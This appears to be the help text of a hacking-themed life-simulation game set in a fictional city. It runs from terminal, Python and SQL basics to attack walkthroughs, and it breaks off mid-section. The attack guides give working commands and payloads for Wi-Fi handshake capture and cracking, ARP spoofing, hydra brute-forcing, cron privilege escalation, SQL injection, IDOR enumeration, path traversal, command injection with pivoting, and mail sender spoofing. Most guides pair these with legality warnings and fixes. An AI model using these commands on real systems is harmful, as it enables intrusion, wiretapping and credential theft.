=== first | Start here | Your first hour
You have a rented room above a bakery, a second-hand laptop and about sixty pounds. This gets you to the end of Monday.

## 1. Open the terminal

It is the dark window at the bottom of the screen. You type a line, press Enter, and the computer does it. Every box like this one has a button that types it for you. Nothing happens until you press Enter yourself.

```sh
whoami
```

That is you. Now see where you are and what is here:

```sh
pwd
ls
cat Documents/start-here.txt
```

`ls` lists files. `cat` shows what is inside one. That is most of it, honestly. The rest is knowing which names to put after them.

## 2. Read your mail

It is on the bar at the bottom. Two people have written to you.

## 3. Earn something

Rent is £95 and it leaves your account on Friday at six. Open the browser, go to [gigwell.qtr](https://gigwell.qtr/) and take a job marked **Code**. There is a guide for that: [Doing a code job](guide:gigs).

## 4. Go outside

Close the laptop with the button in the top corner. **M** is the map, **P** is the phone, **E** uses whatever you are looking at. Walk to a café. Your laptop works there too, and so does everybody else's.

## 5. Meet Nyx

The Undercroft is on Viaduct Street, south of the river, under the railway. There are two computers in there that you are allowed to break into. Start with [The range](guide:range).

> Everything in these guides works on the computers in this city. Some of it is legal, some of it is legal if you were asked, and some of it is neither. Each guide says which.

=== terminal | Start here | The terminal, properly
## Moving about

Files live in folders, folders live in folders, and it all starts at `/`. Your own folder is `/home/{user}`, and `~` is short for it.

```sh
cd ~/Documents
pwd
cd ..
ls -la
```

`..` means the folder above. `ls -la` shows everything, including names that start with a dot, which are hidden by being slightly boring.

## Less typing

- **Tab** finishes a name for you. Press it twice to see the choices.
- **Up** brings back the last line. `history` shows all of them.
- **Ctrl C** stops whatever is running.
- `man` followed by a command explains it. `man ls`, for instance.

## Joining things together

A `|` takes what one program says and hands it to the next.

```sh
ls /usr/bin | wc -l
ls /usr/bin | grep zip
```

A `>` puts the answer in a file, replacing whatever was there. `>>` adds to the end.

```sh
echo "buy bread" > list.txt
echo "buy other bread" >> list.txt
cat list.txt
```

## Finding things

```sh
find ~ -name "*.txt"
grep -r "bread" ~
```

`find` looks at names. `grep` looks inside.

=== files | Start here | Files, owners and permissions
Run `ls -l` and look at the left-hand side.

```sh
ls -l Documents
```

```
-rw-r--r-- 1 {user} {user}  254 Jun 22 09:04 start-here.txt
```

After the first dash there are three groups of three letters: what the **owner** may do, what the **group** may do, and what **everybody else** may do. `r` is read, `w` is write, `x` is run it as a program.

## Changing them

```sh
echo "my secret" > secret.txt
chmod 600 secret.txt
ls -l secret.txt
```

The numbers add up: 4 for read, 2 for write, 1 for run. So 600 is "I can read and write, nobody else can do anything", and 755 is what most programs have.

`chown` changes who owns a file. Only root may do that.

## Root, and sudo

Root is the user who may do anything. You are not root, but you are allowed to borrow it for one command at a time by putting `sudo` in front.

```sh
sudo cat /etc/shadow
```

It asks for your own password. After that it leaves you alone for a while.

## Why anyone else cares

A great many break-ins are one file with the wrong three letters. If root runs a script every minute and **everybody** can write to that script, then everybody is root. There is one of those on [the range](guide:range).

```sh
find / -perm -0002 -type f 2>/dev/null | head
```

That lists every file on this computer that anyone may change.

=== street | Start here | Getting about
| Key | What it does |
|---|---|
| W A S D | Walk, or drive |
| Shift | Run |
| C | Crouch. Quieter, and harder to see |
| E | Use what you are looking at |
| R | Open the laptop, wherever you are standing |
| M | Map. Click a place to be shown the way |
| P | Phone |

A day lasts about twenty-four minutes. Shops shut. Doors say when they open, and you can wait outside.

## Not walking

- **Buses** stop at the poles. Cheap, and nobody writes down who you are.
- **Cabs** come if you ask on the map. They take cards, and cards remember.
- **Your own car** needs buying, parking and, if you have annoyed it, repairing. Wheelhouse on Exchange Road sells new ones, and Hob has something older.
- **Somebody else's car** is a short sentence with a long ending. See [Doors, cars and other locks](guide:locks).

## Things to look at

Bins, benches, cabinets on street corners, cash machines, the names on door buzzers, people. If the dot appears, there is something you can do. Most things have more than one.

## Eating and sleeping

Coffee and food keep you quick on your feet. Being hurt mends by itself, faster if you have eaten. Sleeping at home moves the clock on and mends you completely.

=== hearts | Start here | Being fond of somebody
Everybody has two sides to them on the People page. **How warm they are to you** goes up and down with the week. **The bracelet** is slower, and it is the one that counts.

## The bracelet

Five threads, each from nothing to a hundred.

| Thread | What it is made of |
|---|---|
| Trust | Turning up on time. Telling the truth when it costs you. Doing what you said |
| Spark | Flirting, kissing, doing something a bit stupid together |
| Ease | Time with nothing going on in it |
| Knowing | Asking, listening, remembering it later |
| Care | Looking after, and letting yourself be looked after |

Every fifty, all told, ties a knot, and there are ten. Most knots do something: a name for you, a key to their door, one more card in your hand. The same trick over and over is worth less each time, and every person minds about two of the threads more than the rest.

## Taking a minute

Talk to somebody and choose **Take a minute together**. You are dealt a few ways to be nice, and you get a few goes.

- **Look first.** The line at the top is how they are today. Somebody who has read the same sign three times does not want to be sung at.
- Everybody loves two kinds of affection and cannot be doing with one. It is written down once you have found out.
- Where you are changes what you are dealt. So do rain, night, and being at home.

## Putting a name to it

Once you are seeing somebody, their page has a list of what has to be true before they would say yes to being your girlfriend, or your boyfriend. Ask when the list is done. After that, you might find that one of them is your **soulmate**: eight knots or more, and nobody closer.

You meet people by living through a saga with them. Finish it, and carry the run on, or the last part of the bracelet stays out of reach.

## The long one

Once you are close, somebody will start to look like a person with a plan. Ask. Everybody is trying to do one big thing, and it takes five parts, and each part is something to go and do. Their page keeps the list, under **The long one**.

Somewhere in the middle you will be asked what you think. It matters. Nobody does it both ways in the same run.

## Getting married

1. Buy a ring at Second Chance, or make one at the bench in the back. Everybody has one sort that is right.
2. Choose where, when and how you ask. They have a place, and it is usually somewhere they go by themselves.
3. Fill in the invitation together. Watch their face at each line.
4. Be there. On time.

It does not stop at the wedding. There are anniversaries, every twenty-eight days. There are arguments, and they are about something: work out what would mend it, for that person, and do that.

## How many

The House decides how many people one person may be married to. In the Cellar, it is one. It goes up as you do. Everybody involved has to know about everybody else, and the way they find out should be you.

=== money | Start here | Money
## The bank

Your current account is at Harbour Mutual. The app is on your phone, and the website is [harbourmutual.qtr](https://harbourmutual.qtr/). Rent goes out on Friday at six. If it cannot, Keystone writes to you, and then writes to you again in a different tone.

## Card or cash

A card payment writes down who, where and when. Cash does not. Both work in every shop, and you choose at the counter. The bank does ask questions about large amounts of cash arriving from nowhere.

## Honest work

| What | Where | Roughly |
|---|---|---|
| Code jobs | [gigwell.qtr](https://gigwell.qtr/) | £28 to £235 |
| Mending somebody's laptop | gigwell, then visit them | £45 to £85 |
| Fixing a company's website | gigwell | £210 to £360 |
| Finding holes for companies that asked | [fairplay.qtr](https://fairplay.qtr/) | up to £900 |
| Sorting parcels | Northgate, nights | by the parcel |
| Mining Quarks | your own graphics card | less than the electricity, usually |

## The other kind

There is another board. It pays in Quarks and it is on the other side of [Tor](guide:tor). The money is better. The holidays are longer, and somebody else locks the door.

## Spending it

Volt sells laptops, graphics cards and small radios. Keystone lets and sells homes, from a room by the docks to a glass house on the hill. More memory and a better graphics card really do make things faster: `hashcat` on a good card gets through a list in the time it takes to say so.

=== python | Writing code | Python in twenty minutes
Open the **Editor**, make a new file and call it `hello.py`. Press **Run** at the top. Or do it all in the terminal:

```sh
echo 'print("hello")' > hello.py
python3 hello.py
```

## Names for things

```py
rent = 95
paid = 28 + 30
left = rent - paid
print("Still to find:", left)
```

## Choosing

```py
hour = 23

if hour < 12:
    print("morning")
elif hour < 18:
    print("afternoon")
else:
    print("go home")
```

The spaces at the start of the line matter. They are how Python knows what belongs to what.

## Lists, and doing something to each

```py
jobs = [28, 30, 95]
total = 0
for pay in jobs:
    total += pay
print(total, sum(jobs), max(jobs))
```

## Dictionaries

A dictionary looks things up by name.

```py
phone = {"tom": "0117", "ada": "0118"}
phone["nyx"] = "ask her"
for name, number in phone.items():
    print(name, number)
```

## Your own commands

```py
def cost(price, how_many=1):
    """what it comes to, in pounds"""
    return round(price * how_many, 2)

print(cost(2.8, 3))
```

`return` hands the answer back. `print` only shows it. Code jobs check what you **return**.

## Text

```py
line = "  coffee, 3.40 "
name, price = line.strip().split(",")
print(name.upper(), float(price) + 1)
```

## When it goes wrong

Read the **last** line of the error first. It says what happened. The line above says where.

```py
try:
    n = int("twelve")
except ValueError as e:
    print("that is not a number:", e)
```

=== letters | Writing code | One letter each
A mail merge is the dullest program there is. It takes a list of people, a list of things about them, and writes each person a letter with only their own things in it. Offices do it for gas bills.

It is also the only way I know to undo a certain kind of harm.

## Something to practise on

Two tables: who the people are, and what was written down about them. The second one says **whose** each line is by number.

```sh
rm -f book.db
sqlite3 book.db "CREATE TABLE customers(id INTEGER, name TEXT, mail TEXT)"
sqlite3 book.db "CREATE TABLE seen(customer INTEGER, at TEXT, what TEXT)"
sqlite3 book.db "INSERT INTO customers VALUES (1,'Me','{user}@postbox.qtr'),(2,'Also me','{user}@postbox.qtr')"
sqlite3 book.db "INSERT INTO seen VALUES (1,'Monday','the price of a bicycle'),(2,'Monday','is it going to rain'),(1,'Tuesday','bicycle, second-hand')"
sqlite3 book.db "SELECT name, what FROM customers JOIN seen ON seen.customer = customers.id"
```

## The program

Save it as `letters.py`. Read it before you run it: the important line is the one with the question mark.

```py
import sqlite3, smtplib
from email.mime.text import MIMEText

ME = '{user}@postbox.qtr'
con = sqlite3.connect('book.db')
post = smtplib.SMTP('mail.postbox.qtr', 25)

for who, name, mail in con.execute('SELECT id, name, mail FROM customers').fetchall():
    lines = con.execute('SELECT at, what FROM seen WHERE customer = ? ORDER BY at', (who,)).fetchall()
    if not lines:
        continue
    text = 'Dear ' + name + ',\n\nSomebody was keeping this about you. It is yours.\n\n'
    for at, what in lines:
        text += '  ' + at + '  ' + what + '\n'
    letter = MIMEText(text)
    letter['Subject'] = 'This belongs to you'
    letter['From'] = ME
    letter['To'] = mail
    post.sendmail(ME, [mail], letter.as_string())
    print('sent', len(lines), 'lines to', name)

post.quit()
```

Two letters in your mail, and neither one has the other's bicycle in it.

## Before you press enter on a real one

Do it in this order. Everybody who has ever sent the wrong thing to four thousand people skipped one of these.

- **Print first.** Put a `#` in front of the `sendmail` line and print `text` instead. Read three of them.
- **Send them all to yourself.** Change the address to your own and look at what arrives.
- **Then send.** You cannot fetch a letter back.
- `WHERE customer = ?` is the whole program. Leave it out and everybody gets everybody.

## If the list is on a computer that cannot send mail

Some machines are only connected to one other machine. You can go through the one in the middle, and bring a file home the same way.

```sh skip
ssh -J you@middle.qtr them@inside
scp -J you@middle.qtr them@inside:/srv/book.db .
```

If you are let into the one in the middle and find a key on it, `ssh` will not use a key that everybody can read. Copy it somewhere of your own and shut it: `cp key ~/k; chmod 600 ~/k; ssh -i ~/k them@inside`.

## Put your name on it, or do not

If the letters come from your own address, people can answer you. If they do not, they cannot. Both are kind. Only one of them gets you a cake.

=== gigs | Writing code | Doing a code job
1. Go to [gigwell.qtr](https://gigwell.qtr/), pick a job marked **Code** and take it.
2. Read what it asks for. The name of the function matters: they will call it by that name.
3. Press **Open in the editor**, or copy the starting code across.
4. Write it. Try it. Try the examples from the page.
5. Paste it back in and send it. They run it against examples you have not seen. If one fails, it says which.

## An example

They want `total(lines)`, where each line of a till roll is a name, a space and a price.

```py
def total(lines):
    t = 0
    for line in lines:
        price = line.split()[-1]
        t += float(price)
    return round(t, 2)

print(total(["rye loaf 3.60", "tea 1.90"]))
```

`split()` cuts the line at the spaces and `[-1]` is the last piece, so it does not matter how many words are in the name.

## Things that catch people

- An empty list. What should come back?
- Capitals and stray spaces. `strip()` and `lower()` are your friends.
- Money. Round it at the end, not at every step.
- Printing the answer when they asked you to return it.

There is no limit on tries, and nobody can see how many you needed.

=== bash | Writing code | Shell scripts and doing things on a timer
Anything you can type, you can save in a file and run again.

```sh
cat > backup.sh <<'EOF'
#!/bin/bash
# copy Documents somewhere with today's date on it
to=~/backup-$(date +%F)
mkdir -p "$to"
cp -r ~/Documents "$to"
echo "copied $(ls ~/Documents | wc -l) things to $to"
EOF
chmod +x backup.sh
./backup.sh
```

`$(...)` runs a command and puts the answer in its place. The quotes round `"$to"` are there for the day somebody puts a space in a name.

## Loops

```sh
for n in 1 2 3; do echo "number $n"; done
```

```sh
for h in volt.qtr perch.qtr hush.qtr; do
  echo "$h $(curl -s -o /dev/null -w '%{http_code}' https://$h/)"
done
```

## Every day at three

```sh
(crontab -l 2>/dev/null; echo "0 3 * * * /home/{user}/backup.sh") | crontab -
crontab -l
```

The five things in front are minute, hour, day, month and day of the week. A star means "every". The system's own timers live in `/etc/cron.d`, and reading them on other people's computers is a very good habit.

=== sql | Writing code | Talking to databases
Nearly every website keeps its things in a database: tables with rows and columns, like a spreadsheet that answers questions. You can make one yourself.

```sh
sqlite3 shop.db "CREATE TABLE loaves (id INTEGER PRIMARY KEY, name TEXT, price REAL)"
sqlite3 shop.db "INSERT INTO loaves (name, price) VALUES ('rye', 3.6), ('white', 2.4), ('seeded', 3.9)"
sqlite3 shop.db "SELECT name, price FROM loaves WHERE price > 3 ORDER BY price DESC"
```

Read it aloud and it is almost a sentence: **select** these columns **from** that table **where** this is true.

## What is in here?

```sh
sqlite3 shop.db ".tables"
sqlite3 shop.db "SELECT sql FROM sqlite_master"
```

Every one of these databases has a table called `sqlite_master` that describes all the others. Remember it. It comes up again in [Quotes are doors](guide:sqli).

## Counting and adding

```sh
sqlite3 shop.db "SELECT COUNT(*), ROUND(AVG(price), 2) FROM loaves"
```

## Changing things

```sql
UPDATE loaves SET price = 4.2 WHERE name = 'rye';
DELETE FROM loaves WHERE name = 'white';
```

Without the `WHERE`, that changes or deletes **everything**. Everybody does it once.

The **Database** app does all of this with a mouse, and lets you type SQL when the mouse runs out.

=== git | Writing code | Git, and what people forget in it
Git keeps every version of a folder. All of them. This is wonderful right up to the moment somebody saves a password in one.

```sh
mkdir diary && cd diary
git init
echo "day one" > notes.txt
git add notes.txt
git commit -m "start"
git log
```

## Other people's

Companies keep code at [shed.qtr](https://shed.qtr/). Some of it is public, and some of it is public by accident.

```sh
cd ~
git clone https://shed.qtr/guildhall/junctions
cd junctions
ls
git log --oneline
```

Look at that second message. Somebody removed a key from the project. From the **latest** version of the project.

```sh
git log -p
```

`-p` shows what changed each time. A line with `-` in front of it was taken out, and it is still there to read.

## If it is your key

Deleting it is not enough. Change the key. Anyone could have copied it while it was there, and you will never know whether they did.

=== repair | Writing code | Mending other people's laptops
Take a **Visit** from [gigwell.qtr](https://gigwell.qtr/) and go to the address. You sit down at their computer. It is not yours, so leave it tidier than you found it.

## Where to look

**The browser goes to the wrong place.** Names are looked up in this file before anybody asks the network:

```sh
cat /etc/hosts
```

If the bank is in there, somebody put it there. Take the line out with `sudo nano /etc/hosts`.

**It is slow and hot.** See what is eating the processor.

```sh
ps aux --sort=-%cpu | head -5
```

Stop it with `kill` and its number, then find what starts it: `systemctl`, `crontab -l`, and `/etc/cron.d`. If you only stop it, it will be back in the morning.

**You do not have permission.** Files copied from elsewhere can belong to somebody who does not exist.

```sh
ls -l ~/Pictures
```

`sudo chown -R name:name folder` gives them back.

**No space left.** Find the enormous one.

```sh
df -h
sudo du -ah / 2>/dev/null | sort -rh | head -8
```

**Locked out.** If there is another account that may use sudo, log in as that and set a new password with `sudo passwd name`.

When it works, tell them so, from the job's page. They check before they pay.

=== net | Networks | Addresses, ports and names
```sh
ip a
```

Your laptop has an address on **this** network, probably starting `192.168`. That one means nothing outside. Out in the city everybody behind the same router shares one address, the router's:

```sh
curl -s https://lantern.qtr/ip
```

That second address is the one that ends up in other people's logs.

## Names

Nobody remembers numbers, so there is a phone book called DNS.

```sh
dig volt.qtr
dig volt.qtr MX
```

`A` records are addresses, `MX` says where the mail goes and `TXT` can say anything, including things it should not. `whois` says who an address belongs to.

```sh
whois volt.qtr
```

## Ports

One computer can run many services. Each one listens on a numbered door.

| Port | Usually |
|---|---|
| 22 | SSH, a terminal on somebody else's computer |
| 53 | DNS |
| 80, 443 | Web, plain and encrypted |
| 21, 23 | FTP and telnet. Old, unencrypted, still about |
| 25 | Mail |

```sh
nc -zv volt.qtr 443
```

See which doors are open on your own computer:

```sh
ss -tln
```

## Is it the network or is it me?

```sh
ping -c 2 volt.qtr
traceroute volt.qtr
```

=== nmap | Networks | Seeing what is on a network
**Your own network, or one you were asked to look at.** Doing this to a stranger is how detectives learn your address.

```sh
sudo apt install -y nmap
```

First, who is here?

```sh
nmap -sn 192.168.50.0/24
```

`/24` means "every address that starts with these three numbers". Use your own three, from `ip a`.

Then, what does one of them do?

```sh
nmap -sV 192.168.50.1
```

`-sV` asks every open port what it is. Old version numbers are worth writing down. `-p-` tries all sixty-five thousand ports and takes a while.

## Reading the answer

- **open**: something is listening.
- **closed**: the computer answered, and there is nothing there.
- **filtered**: silence. A firewall is throwing your questions away.

The router is nearly always `.1`. Put its address in the browser. The name and password are printed on the bottom of the box, and an extraordinary number of people have never changed them.

=== http | Networks | How a web page gets to you
The browser hides all of this. `curl` does not.

```sh
curl -si https://volt.qtr/ | head -12
```

First a number: 200 is fine, 302 is "go over there", 403 is "no", 404 is "never heard of it", 500 is "you broke me". Then headers. Then, after an empty line, the page.

## Asking and telling

Looking at a page is a **GET**. Sending a form is a **POST**. With `-d`, curl sends a form:

```sh
curl -s -d "handle=someone" -d "password=guess" https://perch.qtr/login | grep -io "wrong[^<]*" | head -1
```

Anything a web page can send, you can send without the page. A menu with three choices is a suggestion. A box that only allows numbers is a suggestion. The only checks that count are the ones on the server.

## Cookies

The web has no memory. When you log in, the server gives you a ticket, and your browser shows it again with every request. `-c` saves the tickets to a file and `-b` shows them.

```sh
curl -s -c jar.txt -L -d name={user} https://app.ironworks.qtr/ > /dev/null
cat jar.txt
```

Somebody who has your ticket **is** you, as far as the server can tell.

## Look at the source

In the browser, right-click and choose **View source**. Look for comments, hidden fields and addresses that are not linked from anywhere. Then try `/robots.txt`, which is a list of places a company would rather you did not look, written down and put on the internet.

=== ssh | Networks | SSH, and keys instead of passwords
SSH gives you a terminal on another computer.

```sh skip
ssh student@10.0.13.101
```

The first time, it shows you a fingerprint and asks if you are sure. That is so that you would notice if one day it changed. `exit` brings you home.

## Keys

A password can be guessed. A key cannot, in any useful amount of time.

```sh
ssh-keygen -t ed25519 -N "" -f ~/.ssh/id_ed25519
ls -l ~/.ssh
```

Two files. The one ending `.pub` you may give to anybody. The other one never leaves this laptop.

```sh skip
ssh-copy-id root@yourname.ternbox.qtr
```

That puts the public half on the other computer. From then on it knows you.

## Copying files

```sh skip
scp notes.txt student@10.0.13.101:
scp student@10.0.13.101:flag.txt .
```

The colon is what makes it another computer. Without it you have made a file with an odd name.

## Tunnels

`-L 8080:10.40.2.10:80` makes port 8080 here come out at port 80 over there, seen from the computer in the middle. It is how you reach something that only its neighbours can see.

=== mail | Networks | How post works, and how it lies
Mail is older than the web and trusts everybody. Learn it once by hand and you will never quite trust a letter again.

## Who takes the letters

Every name has a post office. The name system says where.

```sh
dig +short MX brindle.qtr
nc -zv mail.brindle.qtr 25
```

Port 25 takes letters in. Ports 110 and 143 let the owner read them.

## Posting one by hand

A mail program does nothing clever. It says these lines, one at a time. You can type them after `nc mail.postbox.qtr 25`, or send them all together:

```sh
printf 'EHLO me\nMAIL FROM:<{user}@postbox.qtr>\nRCPT TO:<{user}@postbox.qtr>\nDATA\nSubject: Hello me\nFrom: The King <king@palace.qtr>\n\nI am not the king.\n.\nQUIT\n' | nc mail.postbox.qtr 25
```

Look in your mail. It says it is from the king. The `From:` line is part of the letter, like the address you write at the top of a page, and nobody checks it.

There is an easier way to hand over a whole letter:

```sh
printf 'Subject: Hello again\nFrom: king@palace.qtr\n\nStill not him.\n' | sendmail {user}@postbox.qtr
```

## The line that catches it

A name can publish a list of the addresses allowed to post for it. It is called SPF, and it is one line of text.

```sh
dig +short TXT brindle.qtr
dig +short TXT volt.qtr
```

`-all` at the end means anybody else is lying, so throw it away. The insurers have one. The shop has none, so anyone can be the shop.

When you open a letter, press **Where it came from**. It shows the address it really came from, and whether that address was on the list. `pass` is good. `fail` is a liar. `none` means nobody ever wrote a list.

## Reading a mailbox without a mail program

Yours, for instance. Put your own password where it says so.

```sh skip
printf 'USER {user}\nPASS yourpassword\nLIST\nRETR 1\nQUIT\n' | nc mail.postbox.qtr 110
```

Everything there travelled as plain text, the password too. Anybody [listening on the same Wi-Fi](guide:sniff) has it now. Use the mail program, or a [VPN](guide:vpn).

## Your own post office

On [your own server](guide:server), once it is up:

```sh vps
sudo apt install -y postfix dovecot-imapd
sudo postconf -e "mydestination = $(hostname -f)"
sudo systemctl restart postfix
printf 'Subject: First\n\nIt works.\n' | sendmail root@$(hostname -f)
tail -1 /var/log/mail.log
```

Everybody with an account on that computer now has a mailbox there. So has everybody who guesses their password, so [stop the guessing](guide:harden).

## The rules

Pretending to be somebody else's bank is fraud, even if the bank made it easy. The mail server writes down the address you came from, and the police know how to read.

=== wifi | Networks | Wi-Fi
```sh
nmcli dev wifi list
```

`--` under SECURITY means anyone may join, and that everybody who has joined can hear everybody else. The bars tell you how close you are. Walk about: your phone keeps a list of every name it has heard.

## Joining

```sh skip
nmcli dev wifi connect "Tern Coffee"
nmcli dev wifi connect "Packet Inn" password penguin1
```

Most guest passwords are on a wall, a receipt or a chalkboard. Look up. Ask at the counter. Read the bin. None of that is hacking and all of it works.

## Without asking

This is illegal on a network that is not yours. Yours is at home, and it is a fine place to practise.

The card inside your laptop can only hear its own network. You need one that hears everything: the Longear, £45 from [Volt](https://volt.qtr/), or anything with two antennas and no manners. Plug it in from **Bag** on your phone.

```sh
sudo apt install -y aircrack-ng wordlists
```

```sh skip
sudo airmon-ng start wlan0
```

The card is now in **monitor mode**, and you are offline until you switch it back. Listen:

```sh skip
sudo airodump-ng wlan0mon
```

Write down the BSSID and the channel of the one you want. Then listen only to it, and keep what you hear:

```sh skip
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w catch wlan0mon
```

When a phone joins a WPA2 network the two of them prove to each other that they know the password, without saying it. That is the **handshake**, and airodump tells you when it has one. Either wait for somebody to come home, or in a second window give everybody a small push:

```sh skip
sudo aireplay-ng -0 3 -a AA:BB:CC:DD:EE:FF wlan0mon
```

Now you can go home. The guessing happens on your own computer, and nobody can see it.

```sh skip
aircrack-ng -w /usr/share/wordlists/passwords.txt catch-01.cap
```

If the password is not in the list, it is not in the list. Three words and a number, chosen by the box, will outlive all of us.

```sh skip
sudo airmon-ng stop wlan0mon
```

=== sniff | Networks | Listening to a network
Join an open Wi-Fi and everyone on it is talking in the same room. This is wiretapping, unless they know you are doing it.

```sh
sudo apt install -y tcpdump dsniff
```

```sh skip
sudo tcpdump -n -A port 80
```

`-A` shows the text. What you will see is mostly **names**: which sites people look up, and when. What is on those sites is encrypted, if the address starts `https`. If it starts `http`, it is all there, including what they typed.

The **Packets** app shows the same thing with colours, and joins a conversation back together when you click on it.

## Being in the middle

On most networks you only hear what is meant for you. `arpspoof` tells everybody that you are the router.

```sh skip
sudo arpspoof 192.168.12.1
```

Leave it running and watch with tcpdump in another window. Their traffic comes to you first and goes on to the real router after. Offices, banks and police stations have equipment that notices this within seconds, and it writes down your card's address.

## What it means for you

On somebody else's Wi-Fi, assume there is a person in the corner doing this. Use a [VPN](guide:vpn). Look at the address bar.

=== bluetooth | Networks | Bluetooth
Short range, chatty, and always on because of the headphones.

```sh
sudo apt install -y bluez
bluetoothctl scan on
bluetoothctl devices
```

Phones, watches, speakers, scales, locks and cars all say hello. Many of them say their owner's name. If you keep seeing the same watch, you are being followed, or you have a neighbour.

```sh skip
bluetoothctl info AA:BB:CC:DD:EE:FF
bluetoothctl pair AA:BB:CC:DD:EE:FF
bluetoothctl connect AA:BB:CC:DD:EE:FF
```

Things that have a screen show a number and ask if it matches. Things with no screen use a fixed one, usually `0000` or `1234`.

Newer cars listen for their key all day long. A **key relay** makes the car think the key in somebody's hallway is standing next to it. That is why some people keep their keys in a biscuit tin.

=== range | Breaking in, with permission | The range: your first two
**Allowed.** Nyx put two computers in the Undercroft for people to break into. Go there, sit down, open the laptop and join the Wi-Fi: `undercroft`, password `ownthespace`.

```sh lan=under
sudo apt install -y nmap wordlists hydra
nmap -sn 10.0.13.0/24
nmap -sV 10.0.13.101
```

## Range 1: a weak password, and a careless timer

SSH is open. The sign on the wall says the user is called `student`. So try the two hundred commonest passwords.

```sh lan=under
hydra -l student -P /usr/share/wordlists/top-200.txt ssh://10.0.13.101
```

Log in with what it finds.

```sh skip
ssh student@10.0.13.101
```

There is a `flag.txt` for you. The other one is in `/root`, and you are not root. So ask what root does when nobody is watching:

```sh on=range1 as=student
cat flag.txt
cat /etc/cron.d/*
ls -l /usr/local/bin/cleanup.sh
```

Root runs that script every minute, and the last three letters say `rwx`. Anybody may write to it. Put a line of your own at the end:

```sh on=range1 as=student
echo "cp /root/flag.txt /tmp/flag; chmod 644 /tmp/flag" >> /usr/local/bin/cleanup.sh
```

Wait a minute. Then:

```sh on=range1 as=student wait
cat /tmp/flag
```

You did not break anything clever. You found a file that trusted everybody.

## Range 2: a login box

Open `http://10.0.13.102` in the browser. Log in as guest, password guest, to see what it looks like when it works. Then put a single `'` in the password box and see what it looks like when it doesn't. The next guide, [Quotes are doors](guide:sqli), explains what to do about that. You want the flag that belongs to **keeper**.

```sh lan=under
curl -s -d username=x -d "password=' OR name='keeper" http://10.0.13.102/ | grep -o "Hello.*"
```

=== sqli | Breaking in, with permission | Quotes are doors
A login box takes what you typed and puts it into a question for the database. If it does that by gluing text together, you can change the question.

Say the code is this:

```py
q = "SELECT * FROM users WHERE name = '%s' AND pass = '%s'" % (name, password)
```

Type `admin' -- ` as the name and look at what comes out:

```sql
SELECT * FROM users WHERE name = 'admin' -- ' AND pass = 'x'
```

Your quote closed theirs. `--` means "the rest is a comment". So the database is asked for admin, and never asked about the password.

## Try it for money

Proof, the bakery downstairs, is on [Fairplay](https://fairplay.qtr/). They pay people to look. Go to `order.proof.qtr/login` in the browser and put `admin' -- ` in the name box, with a space at the end. Or:

```sh
curl -s -c jar.txt -L -d "username=admin' -- " -d password=x https://order.proof.qtr/login | grep -o "FP-[0-9a-f]*"
```

That line starting `FP-` is what Fairplay wants to see. Now read [Writing a report that gets paid](guide:bounty).

## When there is no login, only a search box

If the page shows a list, you can add your own rows to it with `UNION`. Volt's search does this, and Volt has **not** asked anybody to look, so this is a crime with a receipt.

First find out how many columns there are, by counting up until it stops being an error:

```sh skip
curl -s -G --data-urlencode "q=zz' UNION SELECT 1,2,3 --" https://volt.qtr/search
```

When it works, the numbers appear on the page, and they show you which columns are visible. Then put something better in their place. `sqlite_master` tells you the tables:

```sql
zz' UNION SELECT 1, name, sql, 4, 5, 6, 7 FROM sqlite_master --
```

## How to stop it

Never glue. Give the database the question and the answers separately:

```py
db.execute("SELECT * FROM users WHERE name = ? AND pass = ?", (name, password))
```

Now a quote is just a quote.

=== idor | Breaking in, with permission | One number different
**On Fairplay: Ironworks, the gym.** Join on their app, and look at what the page asks for.

```sh
curl -s -c gym.txt -L -d name={user} https://app.ironworks.qtr/ | grep -o "/api/member/[0-9]*" | head -1
```

It asks for member number something. That is you. What happens if you ask for a different one?

```sh
curl -s -b gym.txt https://app.ironworks.qtr/api/member/1002
```

The server checked that you are logged in. It did not check that the page is **yours**. This is the most common hole there is, and it does not look like hacking, because it is only arithmetic.

## All of them

```sh
for i in $(seq 1001 1016); do curl -s -b gym.txt https://app.ironworks.qtr/api/member/$i; echo; done
```

A name, a phone number, a locker and the times they are not at home. Think about that last one for a moment.

You only need one line of this for the report. Look for `FP-`. Then stop reading.

## How to stop it

Before handing over a thing, ask whose it is, and compare that with who is asking. Every time, on the server.

=== paths | Breaking in, with permission | Files it should not hand over
**On Fairplay: the university.** Students, this includes you.

The coursework page hands out files. The name of the file is in the address:

```sh
curl -sk "https://portal.uni.qtr/coursework?file=handbook.txt" | grep -i "doors"
```

What if the file is not coursework? `..` is the folder above, and it works here as well.

```sh
curl -sk "https://portal.uni.qtr/coursework?file=../../../etc/passwd" | tail -4
```

That is a file from the server itself. It lists who has an account. From there you guess: where would the program keep its things?

```sh
curl -sk "https://portal.uni.qtr/coursework?file=../private/proof.txt" | grep -o "FP-[0-9a-f]*"
```

There is a `registry.token` in the same folder. Whoever holds it can write to the grades. You came for the `FP-` line. What you do about the other one says something about you.

## How to stop it

Work out the full path first, then check that it is still inside the folder you meant.

=== cmdi | Breaking in, with permission | The helpful little box
**On Fairplay: the Guildhall.** They have a page where you type an address and it tells you whether it is up. It does that by running `ping` and pasting your words on the end.

In a shell, `;` means "and then".

```sh
curl -s -d "host=127.0.0.1; id" https://guildhall.qtr/status | grep uid
```

You are now running commands on the council's web server, as the user the website runs as. Look around:

```sh
curl -s -d "host=x; ls /home; cat /home/deploy/*" https://guildhall.qtr/status | grep -A20 deploy
```

Somebody left notes. And an `FP-` line. For Fairplay, that is where this ends.

## What is behind it

The notes say this machine is on two networks: the public one, and one with the traffic lights on it. From outside you cannot reach that second one. From **here** you can. Using one computer to reach the next is called pivoting.

```sh skip
curl -s -d "host=x; curl -s http://10.40.2.10/junctions" https://guildhall.qtr/status
```

There is more about what is on the other end in [The streets are computers](guide:streets).

## How to stop it

Do not build a command out of somebody's words. Run the program with a list, so that the words can only ever be one argument, and refuse anything that is not an address to begin with.

=== passwords | Breaking in, with permission | Passwords: guessing, cracking, choosing
## The ones nobody changed

Before anything clever, try `admin` and `admin`. Then the maker's default. Then the name of the company with the year on the end.

## Guessing, at the door

Every guess goes to the real server. It is slow, it is loud, and careful places lock you out.

```sh skip
hydra -l student -P /usr/share/wordlists/top-200.txt ssh://10.0.13.101
```

For a web form, tell it which fields to fill and what failure looks like:

```sh skip
hydra -l demo -P /usr/share/wordlists/top-200.txt console.brightside.qtr http-post-form "/:username=^USER^&password=^PASS^:F=LOOK UP"
```

## Cracking, at home

Computers do not keep your password. They keep a **hash** of it: a fingerprint that is easy to make and impossible to turn back. So you guess, make the fingerprint of the guess, and compare. If you have the file, nobody knows you are doing it.

```sh
